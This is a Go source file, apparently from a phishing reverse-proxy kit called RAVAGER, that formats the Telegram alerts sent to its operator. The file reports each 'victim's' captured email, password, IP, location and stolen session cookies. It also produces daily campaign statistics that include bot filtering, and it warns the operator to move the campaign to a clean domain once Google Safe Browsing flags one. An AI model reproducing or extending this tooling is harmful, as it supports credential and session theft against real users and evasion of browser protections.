// ── proxy/notifyfmt.go ───────────────────────────────────────
package proxy

import (
	"fmt"
	"html"
	"strings"
	"time"
)

// esc escapes a value for Telegram HTML parse mode and turns an empty string
// into an em dash so a row never reads as blank.
func esc(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return "—"
	}
	return html.EscapeString(s)
}

// code wraps a value in monospace for Telegram, escaping it first.
func code(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return "—"
	}
	return "<code>" + html.EscapeString(s) + "</code>"
}

// flagEmoji turns a two-letter country code into its flag emoji, or "" when
// the code is not two ASCII letters.
func flagEmoji(cc string) string {
	cc = strings.ToUpper(strings.TrimSpace(cc))
	if len(cc) != 2 || cc[0] < 'A' || cc[0] > 'Z' || cc[1] < 'A' || cc[1] > 'Z' {
		return ""
	}
	return string([]rune{0x1F1E6 + rune(cc[0]-'A'), 0x1F1E6 + rune(cc[1]-'A')})
}

// uaShort reduces a User-Agent to "Browser · OS" so the alert says what the
// victim was signing in from without dumping the whole header.
func uaShort(ua string) string {
	ua = strings.TrimSpace(ua)
	if ua == "" {
		return ""
	}
	browser := ""
	switch {
	case strings.Contains(ua, "Edg/"):
		browser = "Edge"
	case strings.Contains(ua, "OPR/"), strings.Contains(ua, "Opera"):
		browser = "Opera"
	case strings.Contains(ua, "Chrome/"):
		browser = "Chrome"
	case strings.Contains(ua, "Firefox/"):
		browser = "Firefox"
	case strings.Contains(ua, "Safari/"):
		browser = "Safari"
	}
	osName := ""
	switch {
	case strings.Contains(ua, "Windows"):
		osName = "Windows"
	case strings.Contains(ua, "Android"):
		osName = "Android"
	case strings.Contains(ua, "iPhone"), strings.Contains(ua, "iPad"):
		osName = "iOS"
	case strings.Contains(ua, "Mac OS X"), strings.Contains(ua, "Macintosh"):
		osName = "macOS"
	case strings.Contains(ua, "Linux"):
		osName = "Linux"
	}
	switch {
	case browser != "" && osName != "":
		return browser + " · " + osName
	case browser != "":
		return browser
	default:
		return osName
	}
}

// FmtCapture renders a completed capture as a structured Telegram alert.
// Sections are separated by a rule so the eye can find the credentials first,
// then the network, then the session.
func FmtCapture(v *Victim) string {
	if v == nil {
		return ""
	}
	loc := "—"
	if v.City != "" && v.Country != "" {
		loc = v.City + ", " + v.Country
	} else if v.Country != "" {
		loc = v.Country
	}
	if flag := flagEmoji(v.CountryCode); flag != "" {
		loc = flag + " " + loc
	}
	when := v.LastSeen.UTC().Format("2006-01-02 15:04:05 UTC")
	device := uaShort(v.UserAgent)

	var b strings.Builder
	b.WriteString("<b>🛡️ RAVAGER · CAPTURE</b>\n")
	b.WriteString("<i>" + esc(v.Phishlet) + "  ·  " + esc(when) + "</i>\n")
	b.WriteString("━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
	b.WriteString("👤 <b>IDENTITY</b>\n")
	b.WriteString("   ├ <b>Email</b>  " + code(v.Username) + "\n")
	b.WriteString("   └ <b>Password</b>  " + code(v.Password) + "\n")
	b.WriteString("\n🌐 <b>NETWORK</b>\n")
	b.WriteString("   ├ <b>IP</b>  " + code(stripPort(v.IP)) + "\n")
	b.WriteString("   ├ <b>Location</b>  " + esc(loc) + "\n")
	b.WriteString("   └ <b>ISP</b>  " + esc(v.ISP) + "\n")
	b.WriteString("\n🍪 <b>SESSION</b>\n")
	b.WriteString("   ├ <b>Phishlet</b>  " + code(v.Phishlet) + "\n")
	b.WriteString("   ├ <b>Cookies</b>  " + fmt.Sprintf("%d", len(v.Tokens)) + "\n")
	if device != "" {
		b.WriteString("   ├ <b>Device</b>  " + esc(device) + "\n")
	}
	b.WriteString("   └ <b>Captured</b>  " + esc(when) + "\n")
	b.WriteString("━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
	b.WriteString("📎 <i>Console script attached below.</i>")
	return b.String()
}

// FmtTwoFactor renders a sign-in challenge code.
func FmtTwoFactor(code6 string, minutes int) string {
	return "<b>🔐 RAVAGER — SIGN-IN CODE</b>\n" +
		"━━━━━━━━━━━━━━━━━━━━━━━━\n" +
		"<b>Code</b>  <code>" + html.EscapeString(code6) + "</code>\n" +
		"<b>Expires</b>  " + fmt.Sprintf("%d minutes", minutes) + "\n" +
		"━━━━━━━━━━━━━━━━━━━━━━━━\n" +
		"If this was not you, change the dashboard password."
}

// FmtTwoFactorEnrol renders the enrolment code sent when 2FA is switched on.
func FmtTwoFactorEnrol(code6 string, minutes int) string {
	return "<b>🔐 RAVAGER — ENABLE TWO-FACTOR</b>\n" +
		"━━━━━━━━━━━━━━━━━━━━━━━━\n" +
		"<b>Code</b>  <code>" + html.EscapeString(code6) + "</code>\n" +
		"<b>Expires</b>  " + fmt.Sprintf("%d minutes", minutes) + "\n" +
		"━━━━━━━━━━━━━━━━━━━━━━━━\n" +
		"Enter it in Settings → Security to finish."
}

// FmtTest is the connectivity check sent from Settings and the wizard.
func FmtTest() string {
	return "<b>✅ RAVAGER — TELEGRAM OK</b>\n" +
		"━━━━━━━━━━━━━━━━━━━━━━━━\n" +
		"Alerts are wired up. Captures, sign-in codes and the daily report " +
		"will arrive in this chat."
}

// DailyReport is the data behind the 24-hour status message.
type DailyReport struct {
	Host       string
	Now        time.Time
	Service    string // "active", "failed", "unknown"
	Uptime     time.Duration
	HeapMB     float64
	Goroutines int
	Requests   int64
	Passed     int64
	Spoofed    int64
	Posts      int64
	Errors     int64
	PassRate   float64
	ErrorRate  float64
	Health     string
	Victims    int
	BotTotal   int
	BotBlocked int
	BotAuto    int
	BotHuman   int
	ErrorLines []string
	LogPath    string
}

// FmtDailyReport renders the 24-hour status message. It is deliberately
// scannable: a one-line verdict first, then counters, then the error summary.
func FmtDailyReport(r DailyReport) string {
	var b strings.Builder
	b.WriteString("<b>📊 RAVAGER — DAILY REPORT</b>\n")
	b.WriteString("━━━━━━━━━━━━━━━━━━━━━━━━\n")
	b.WriteString("<b>" + esc(r.Host) + "</b>  ·  " + esc(r.Now.UTC().Format("2006-01-02 15:04 UTC")) + "\n")
	b.WriteString("Service  " + statusWord(r.Service) + "  ·  up " + shortDur(r.Uptime) + "\n")
	b.WriteString("\n<b>TRAFFIC</b>\n")
	b.WriteString("Requests  " + fmt.Sprintf("%d", r.Requests) + "   ·   Gate passed  " + fmt.Sprintf("%d", r.Passed) + "\n")
	b.WriteString("Decoy  " + fmt.Sprintf("%d", r.Spoofed) + "   ·   Form posts  " + fmt.Sprintf("%d", r.Posts) + "\n")
	b.WriteString("Pass rate  " + fmt.Sprintf("%.1f%%", r.PassRate) + "   ·   Error rate  " + fmt.Sprintf("%.1f%%", r.ErrorRate) + "\n")
	b.WriteString("Health  " + healthWord(r.Health) + "\n")
	b.WriteString("\n<b>CAPTURES</b>\n")
	b.WriteString("Sessions  " + fmt.Sprintf("%d", r.Victims) + "\n")
	b.WriteString("Botguard  " + fmt.Sprintf("%d seen · %d blocked (%d auto) · %d human", r.BotTotal, r.BotBlocked, r.BotAuto, r.BotHuman) + "\n")
	b.WriteString("\n<b>SYSTEM</b>\n")
	b.WriteString("Heap  " + fmt.Sprintf("%.1f MB", r.HeapMB) + "   ·   Goroutines  " + fmt.Sprintf("%d", r.Goroutines) + "\n")
	b.WriteString("Errors  " + fmt.Sprintf("%d", r.Errors) + "\n")
	if len(r.ErrorLines) > 0 {
		b.WriteString("\n<b>ERROR LOG</b>  (" + fmt.Sprintf("%d", len(r.ErrorLines)) + " lines, attached)\n")
		b.WriteString("<pre>")
		for i, ln := range r.ErrorLines {
			if i >= 8 {
				b.WriteString("\n… " + fmt.Sprintf("%d", len(r.ErrorLines)-8) + " more in the file")
				break
			}
			if len(ln) > 120 {
				ln = ln[:120] + "…"
			}
			b.WriteString(html.EscapeString(ln))
			b.WriteString("\n")
		}
		b.WriteString("</pre>")
	} else {
		b.WriteString("\n<b>ERROR LOG</b>  clean\n")
	}
	b.WriteString("━━━━━━━━━━━━━━━━━━━━━━━━")
	return b.String()
}

func statusWord(s string) string {
	switch s {
	case "active":
		return "✅ active"
	case "failed":
		return "❌ failed"
	default:
		return "⚠️ " + esc(s)
	}
}

func healthWord(h string) string {
	switch h {
	case "healthy":
		return "✅ healthy"
	case "degraded":
		return "⚠️ degraded"
	default:
		return "💤 idle"
	}
}

func shortDur(d time.Duration) string {
	if d <= 0 {
		return "0m"
	}
	days := int(d.Hours()) / 24
	hours := int(d.Hours()) % 24
	mins := int(d.Minutes()) % 60
	if days > 0 {
		return fmt.Sprintf("%dd %dh", days, hours)
	}
	if hours > 0 {
		return fmt.Sprintf("%dh %dm", hours, mins)
	}
	return fmt.Sprintf("%dm", mins)
}

// DomainAlert is the data behind a Safe Browsing domain reputation alert.
type DomainAlert struct {
	Domain     string
	Categories []string
	Checked    time.Time
}

// FmtDomainFlagged renders the alert sent when a phish domain starts showing up
// in Google Safe Browsing. It is deliberately loud: every link on that domain
// now opens behind a browser warning.
func FmtDomainFlagged(a DomainAlert) string {
	cats := strings.Join(a.Categories, ", ")
	if cats == "" {
		cats = "listed"
	}
	when := a.Checked.UTC().Format("2006-01-02 15:04:05 UTC")
	var b strings.Builder
	b.WriteString("<b>\U0001F6A8 RAVAGER \u2014 DOMAIN FLAGGED</b>\n")
	b.WriteString("\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\n")
	b.WriteString("<b>Domain</b>  " + code(a.Domain) + "\n")
	b.WriteString("<b>Status</b>  \u26A0 flagged by Google Safe Browsing\n")
	b.WriteString("<b>Threat</b>  " + esc(cats) + "\n")
	b.WriteString("<b>Checked</b>  " + esc(when) + "\n")
	b.WriteString("\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\n")
	b.WriteString("Chrome and Edge will show a warning to every visitor on this domain.\n")
	b.WriteString("Stop sending links on it and move the campaign to a clean domain.")
	return b.String()
}

// FmtDomainRecovered is sent once when a previously flagged domain drops off
// the Safe Browsing list.
func FmtDomainRecovered(a DomainAlert) string {
	when := a.Checked.UTC().Format("2006-01-02 15:04:05 UTC")
	return "<b>\u2705 RAVAGER \u2014 DOMAIN CLEARED</b>\n" +
		"\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\n" +
		"<b>Domain</b>  " + code(a.Domain) + "\n" +
		"<b>Status</b>  no longer listed by Google Safe Browsing\n" +
		"<b>Checked</b>  " + esc(when) + "\n" +
		"\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\n" +
		"Browser warnings should clear after their cache refreshes."
}
